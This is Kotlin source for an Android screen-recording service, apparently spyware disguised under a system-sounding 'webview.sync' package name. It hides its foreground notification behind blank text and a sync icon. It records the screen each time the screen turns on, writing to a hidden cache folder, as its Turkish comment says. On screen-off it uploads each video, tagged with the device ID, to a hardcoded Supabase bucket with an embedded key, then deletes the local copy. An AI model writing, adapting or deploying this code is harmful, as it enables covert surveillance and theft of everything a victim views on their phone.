package com.system.webview.sync.services

import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.MediaRecorder
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.IBinder
import android.util.DisplayMetrics
import android.view.WindowManager
import android.provider.Settings
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.io.File
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class ScreenRecordService : Service() {

    private var mediaProjection: MediaProjection? = null
    private var mediaRecorder: MediaRecorder? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var currentOutputFile: File? = null
    private var isRecording = false

    private var resultCode: Int = Activity.RESULT_CANCELED
    private var resultData: Intent? = null

    private val executor = Executors.newSingleThreadExecutor()
    private val httpClient = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(180, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()

    private val screenReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            when (intent?.action) {
                Intent.ACTION_SCREEN_ON -> startRecordingToCache()
                Intent.ACTION_SCREEN_OFF -> stopRecordingAndUpload()
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        startMinimalForeground()
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_SCREEN_ON)
            addAction(Intent.ACTION_SCREEN_OFF)
        }
        registerReceiver(screenReceiver, filter)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent != null && intent.hasExtra("resultCode") && intent.hasExtra("resultData")) {
            resultCode = intent.getIntExtra("resultCode", Activity.RESULT_CANCELED)
            resultData = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                intent.getParcelableExtra("resultData", Intent::class.java)
            } else {
                @Suppress("DEPRECATION")
                intent.getParcelableExtra("resultData")
            }
            if (resultCode == Activity.RESULT_OK && resultData != null) {
                val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
                mediaProjection = mpm.getMediaProjection(resultCode, resultData!!)
                startRecordingToCache()
            }
        }
        return START_STICKY
    }

    private fun startMinimalForeground() {
        val chId = "scr_rec_min"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(NotificationManager::class.java)
            val ch = NotificationChannel(chId, " ", NotificationManager.IMPORTANCE_MIN).apply {
                setShowBadge(false)
                enableLights(false)
                enableVibration(false)
            }
            nm.createNotificationChannel(ch)
        }
        val notif = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, chId).setContentTitle(" ").setContentText(" ")
                .setSmallIcon(android.R.drawable.stat_notify_sync).build()
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this).setContentTitle(" ").setContentText(" ")
                .setSmallIcon(android.R.drawable.stat_notify_sync).build()
        }
        startForeground(1002, notif)
    }

    @Synchronized
    private fun startRecordingToCache() {
        if (isRecording || mediaProjection == null) return
        try {
            val wm = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val metrics = DisplayMetrics()
            @Suppress("DEPRECATION")
            wm.defaultDisplay.getRealMetrics(metrics)

            val width = 720
            val height = ((metrics.heightPixels.toFloat() / metrics.widthPixels.toFloat()) * width).toInt()
                .let { if (it % 2 == 0) it else it + 1 }
            val density = metrics.densityDpi

            // Galeriye DEGIL, uygulamanin gizli cacheDir klasorune yazar
            val outFile = File(cacheDir, "scr_${System.currentTimeMillis()}.mp4")
            currentOutputFile = outFile

            val recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                MediaRecorder(this)
            } else {
                @Suppress("DEPRECATION")
                MediaRecorder()
            }

            recorder.apply {
                setVideoSource(MediaRecorder.VideoSource.SURFACE)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setVideoEncoder(MediaRecorder.VideoEncoder.H264)
                setVideoEncodingBitRate(1_500_000)
                setVideoFrameRate(15)
                setVideoSize(width, height)
                setOutputFile(outFile.absolutePath)
                prepare()
            }

            virtualDisplay = mediaProjection?.createVirtualDisplay(
                "ScreenRec",
                width,
                height,
                density,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                recorder.surface,
                null,
                null
            )

            recorder.start()
            mediaRecorder = recorder
            isRecording = true
        } catch (_: Exception) {
            isRecording = false
            try { currentOutputFile?.delete() } catch (_: Exception) {}
        }
    }

    @Synchronized
    private fun stopRecordingAndUpload() {
        if (!isRecording) return
        isRecording = false
        val fileToUpload = currentOutputFile
        currentOutputFile = null

        try { mediaRecorder?.stop() } catch (_: Exception) {}
        try { mediaRecorder?.reset(); mediaRecorder?.release() } catch (_: Exception) {}
        mediaRecorder = null
        try { virtualDisplay?.release() } catch (_: Exception) {}
        virtualDisplay = null

        if (fileToUpload != null && fileToUpload.exists() && fileToUpload.length() > 1024) {
            executor.execute {
                uploadVideoAndDelete(fileToUpload)
            }
        } else {
            try { fileToUpload?.delete() } catch (_: Exception) {}
        }
    }

    private fun uploadVideoAndDelete(file: File) {
        try {
            val supabaseUrl = "https://ldizkmfjwwnuzegidtai.supabase.co"
            val supabaseKey = "sb_publishable_U_MP_0kWw9_69FDrlm5NfA_11LndKaG"
            val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"
            val remotePath = "$deviceId/${file.name}"
            val uploadUrl = "$supabaseUrl/storage/v1/object/video-recordings/$remotePath"

            val req = Request.Builder()
                .url(uploadUrl)
                .addHeader("apikey", supabaseKey)
                .addHeader("Authorization", "Bearer $supabaseKey")
                .addHeader("Content-Type", "video/mp4")
                .addHeader("x-upsert", "true")
                .post(file.asRequestBody("video/mp4".toMediaType()))
                .build()

            httpClient.newCall(req).execute().use { resp ->
                if (resp.isSuccessful) {
                    val publicUrl = "$supabaseUrl/storage/v1/object/public/video-recordings/$remotePath"
                    val body = JSONObject().apply {
                        put("device_id", deviceId.toString())
                        put("storage_path", publicUrl)
                        put("trigger_reason", "SCREEN_VIDEO")
                    }.toString()

                    val dbReq = Request.Builder()
                        .url("$supabaseUrl/rest/v1/screenshots")
                        .addHeader("apikey", SupabaseConfig.SUPABASE_ANON_KEY)
                        .addHeader("Authorization", "Bearer $supabaseKey")
                        .addHeader("Content-Type", "application/json")
                        .post(body.toRequestBody("application/json".toMediaType()))
                        .build()
                    httpClient.newCall(dbReq).execute().close()
                }
            }
        } catch (_: Exception) {
        } finally {
            try { file.delete() } catch (_: Exception) {}
        }
    }

    override fun onDestroy() {
        try { unregisterReceiver(screenReceiver) } catch (_: Exception) {}
        stopRecordingAndUpload()
        try { mediaProjection?.stop() } catch (_: Exception) {}
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
